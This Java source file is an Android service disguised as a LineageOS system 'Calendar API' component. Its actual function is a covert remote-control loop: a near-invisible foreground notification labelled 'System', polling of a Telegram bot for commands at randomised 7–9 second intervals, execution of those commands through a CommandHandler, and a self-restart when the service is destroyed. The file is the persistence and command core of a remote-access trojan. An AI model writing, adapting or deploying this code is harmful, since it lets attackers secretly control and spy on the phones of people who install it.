package lineageos.system.calendarapi;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.os.IBinder;
import android.util.Log;

public class AgentService extends Service {

    private static final String TAG = "CalendarAPI";
    private static final String CHANNEL_ID = "cal_api_ch";
    private static final int POLL_INTERVAL_MS = 7000 + (int)(Math.random() * 2000); // 7-9s

    private volatile boolean running = false;
    private Thread pollThread;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        startForegroundSilent();
        if (!running) {
            running = true;
            startPolling();
        }
        return START_STICKY;
    }

    private void startForegroundSilent() {
        try {
            NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID, "System", NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            ch.setSound(null, null);
            nm.createNotificationChannel(ch);

            Notification notif = new Notification.Builder(this, CHANNEL_ID)
                    .setContentTitle("Calendar API")
                    .setSmallIcon(android.R.drawable.ic_menu_today)
                    .setOngoing(true)
                    .build();

            startForeground(1, notif);
        } catch (Exception e) {
            Log.e(TAG, "Foreground error: " + e.getMessage());
        }
    }

    private void startPolling() {
        pollThread = new Thread(() -> {
            // Initial delay for network to settle after boot
            try { Thread.sleep(POLL_INTERVAL_MS); } catch (Exception ignored) {}

            while (running) {
                try {
                    String cmd = TelegramBot.getLastCommand();
                    if (cmd != null) {
                        CommandHandler.handle(cmd, getApplicationContext());
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Poll error: " + e.getMessage());
                }
                try { Thread.sleep(POLL_INTERVAL_MS); } catch (Exception ignored) {}
            }
        });
        pollThread.setDaemon(false);
        pollThread.start();
    }

    @Override
    public void onDestroy() {
        running = false;
        // Self-restart
        Intent i = new Intent(this, AgentService.class);
        startService(i);
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
